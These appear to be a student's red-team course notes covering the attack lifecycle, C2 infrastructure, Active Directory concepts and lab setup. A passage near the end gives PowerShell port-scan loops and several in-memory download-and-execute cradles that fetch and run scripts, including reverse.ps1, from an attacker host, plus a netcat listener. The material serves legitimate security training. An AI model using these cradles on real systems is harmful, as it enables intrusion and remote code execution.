## Section 1.1 - What is Red Teaming
- Group of hackers to test organization infrastructure
- 3 groups of hackers including cyber, social and physical
- Emulation involves copying the APTs when threat-int warns about threat actor while simulation is mimicking them when there is no real attack
- "Leave no footprints behind"
- What is the difference between pentesting and red teaming?

## Section 1.2 - Red Team Attack Lifecycle
- OSINT: osintframework
- ACCESS: get remote access to the target machine
- PRIVESC: get rootperms or root-like perms / priv-groups access / admin access
- PERSISTENCE: reset pass and form backdoor
- LAT-MOV: internal phishing / attack remote services with help of recon data
- EVASION: hide in safe processes / impair defenses like disabling AV
- COLLECTION: enum within network, backup / clipboard data
- EXFILTRATE: automated network exfiltrate / physical exfiltration (pendrive)

## Section 1.3 - Red Team Infra
- C2 server: maintain comms with compromised systems 
- Payload server: hosting mal scripts, accessible from both attacker/victim machine
- Redirector server: reverse-proxy traffic to c2 server
- APT simulation/emulation
- Exploit: code to take adv of loophole/vuln
- DMZ/perimeter-net/screened-subnet: subnetwork exposing org external facing services to public/internet, add security to core LAN with strong firewalls between DMZs and internal org network
- TTPs: tactic is WHY/highlev overview, technique is HOW is the method to achieve tactic, procedure is EXACTLY HOW/step-by-step implementation of running processes
- Listener: waits for incom conns from target (nc -lvnp <port>)
- Exploitation: follows ONLY after detailed enum / sure-shot method to breach system by taking adv of vuln. eg RFI
- Payload: The stuff that happens after exploit/breach into system is done. eg rev-shell after RFI and connect back to listener
- Singles: do a specific task payload/windows/adduser
- Stager: delivery person to run immediately on victim and discard itself later using conn-back to attack-net and download larger payload. stager itself is very small
- Stage: larger payload that runs directly in-mem (avoiding disk-writes), exec operational capability (c2 beacon, meterpreter, mimikatz)
- Shell & RDP: non-gui/gui interaction with target

## Section 1.4 - Enterprise Env overview
- RBAC concepts applied in various types of servers
- Web server: apache/nginx, http(s) over TLS/SSL, certificates, encryption
- Mail server: SMTP + IMAP + POP3
- Database server: MySQL, mssql, Oracle-TNS
- Bastion Host: (jump server) configured to withstand attacks, hosts single application eg proxy server and other services limited to reduce threat. conn via SSH/RDP. once remote-conn est with bastion, it acts as jump-server to SSH/RDP with private subnets
- Automation Server: jenkins/teamcity/bamboo to automate building,testing,deploying
- Active Directory: manages resources of org (users,shares), provides access rules & relationship between resources, stores info about objects on network and makes available to users and admins. centralized mgmt of all virtual assets in org
* Forest: single instance of AD, collection of domain controllers that trust each other
* Domains: containers within scope of forest
* OUs: logical grouping of users, computers and other resources
* Groups: Collection of users or other groups - priv/non-priv
- Active Directory Objects - physical entities that make up organized network
* Domain Users: user acc allowed to auth machines/servers in domain
* Domain Groups: assign perms to access resources in any domain
* Domain Controller: central server that RESPOND to sec auth req & MANAGE users,groups,comp etc. DC contains copy of AD database
* Global Catalog: specific type of DC that has ro copy of all domain naming context in forest. boosts up searches in domain
* Data store: stores AD DB info
* GPO: collection of policies applied to set of user,domain/domain-object etc
* TGT: ticket used for authentication
* TGS: ticket used for authorization
- Kerberos Delegation: app server can act on behalf of user and req the database server
* Unconstrained Delegation: appsvr req ANY service on ANY server in domain (by-default-enabled in DC)
* Constrained Delegation: appsrv req SPEC service on SPEC servers
- Domain Trusts: relation btw two domains/forests for users/services of one access other
* Parent-child, forest-forest, tree-root trusts types
* Direction of trust is opp to dir of access. trusted domain to trusting domain is direction of trust and vice versa for access.
* Trusts usually there between domains of a forest but not btw forests. 
- Authorization in AD - user security token (checks if user is part of ACL for req obj)
* security token = user rights, group sid, individual sid - created when domain user logged in
* each user/sec group accesses any securable obj using SID (security identifier)
* DACL : discretionary access control list (user/grp allowed or denied access)
* SACL : system access control list (read/write/delete ops audited for user/grp)
* Group & Ind SID matched with DACL entries to see if user is explicitly denied access then checks if it is permitted

## Section 1.5 - Technologies exploitation in Red Teaming
- Web: OWASP Top 10, chaining vulnerabilities
- Net
- Cloud: aws, azure, gcp. org on-premise network directly connected to cloud services (door-to-internal network)
- Physical: cctvs, keypad, wireless inter-video comms, motion-sensors, single/double deadbolts, door-window locks, steel sec doors, remote entry gates
- Wireless
* default ssids, passwords, wep, wpa old standards, wpa2 krack vuln, wifi-access points, evil-twin, mitm, packet-sniffing, mac-spoofing

## Section 2.1 - Virtual Env setup and config

## Section 2.2 - Setting up attacker machine

## Section 2.3 - External Red Team Lab setup
- Ext net
* Kali, web-server, employee machine

## Section 2.4 - Internal Red Team Lab setup
- AD Lab setup
* Domain controller, employee machine, application server

## Section 3.1 - External infra overview
- web/net related vuln to get initial foothold
- cyber kill chain: recon, scanning/enum, gain-access, post-exp, persist, remove-footprints

## Section 3.2 - External exposed service exp
- passive recon
* whois <target>
* recon-ng
- active recon
* nmap
- scanning enum
* Host discovery: 
Protocols: arp (ip to mac), icmp (ping/control-msgs)
Tools: netdiscover, arp-scan, nmap -sn
* Port scan (TCP/UDP)
* Service Version
* OS 
- Vulnerability assessment: identification -> analysis -> risk assessment -> remediation
* nessus, acunetix, qualys, netsparker, metasploit, amazon inspector
- vulnerabilities: XSS, SQLi, Command Injection, File Inclusion, Brute force, File upload
- persistence: user-land, kernel-land,boot-level
* unix/local/at_persistence (session name is must)

## Section 4.1 - Internal infra overview
- websrv -> router -> internal net (domain controller, app server, employee system)
## Section 4.2 - Infra enum
- internal net mostly compromises of AD env
- need to find misconfigs
- builtin powershell via internal net for enum
* TCP port scan:
```pwsh
1..1024 | % {echo ((new-object Net.Sockets.TcpClient).Connect("10.0.0.100",$_)) "Port $_ is open!"} 2>$null
```
* Scan ip addresses 10.1.1.1-5 and some specific common TCP ports
```pwsh
1..20 | % { $a = $_; write-host "------"; write-host "10.0.0.$a"; 22,53,80,445 | % {echo ((new-object Net.Sockets.TcpClient).Connect("10.1.1.$a",$_)) "Port $_ is open!"} 2>$null}
```
- In local env we have 3 machines setup in a domain env: domain-controller, appserver, employee system
- Powershell lateral movement : powershell remoting and web-based remoting
- Invoke powershell module (scripts with ext .ps1, .psm1, .psd1)
```pwsh
Import-Module <Module_Name.ps1>
..\<Script_Name>.ps1 (Dot-sourcing script)
```
- powershell in-mem download and execute cradle
```pwsh
iex (iwr 'http://192.168.2.2/file.ps1')
$down = [System.NET.WebRequest]::Create("http://192.168.2.2/file.ps1")
$read = $down.GetResponse()
IEX([System.IO.StreamReader]($read.GetResponseStream())).ReadToEnd()
$file=New-Object -ComObject
Msxml2.XMLHTTP; $file.open('GET','http://192.168.2.2/file.ps1',$false);$file.send();iex $file.responseText
iex (New-Object Net.WebClient).DownloadString('http://192.168.2.2/reverse.ps1')
$ie=New-Object -ComObject
InternetExplorer.Application;$ie.visible=$False;$ie.navigate('http://192.168.2.2/reverse.ps1');sleep 5;$response=$ie.Document.body.innerHTML;$ie.quit();iex $response
```

### Module 5
- Domain Controller, Domain Admins, Appserver, Employee Server
- Powershell remoting, web based powershell remoting
```sh
iex (iwr 'http://...')
```
```mermaid
flowchart LR
    %% Node Styling
    classDef default fill:#1f2937,stroke:#4b5563,stroke-width:2px,color:#fff;
    classDef critical fill:#7f1d1d,stroke:#ef4444,stroke-width:2px,color:#fff;

    A[Reconnaissance] --> B[Enumeration]
    B --> C[Local Privilege Escalation]
    C --> D[Admin Reconnaissance]
    D --> E[Lateral Movement]
    E --> F[Domain Admin]
    F --> G[Cross-Domain]
    G --> H[Persistence]

    %% Apply highlight to critical milestone
    %%class F critical;
```
- powershell and wmi
- https://www.sans.org/blog/kerberos-in-the-crosshairs-golden-tickets-silver-tickets-mitm-and-more



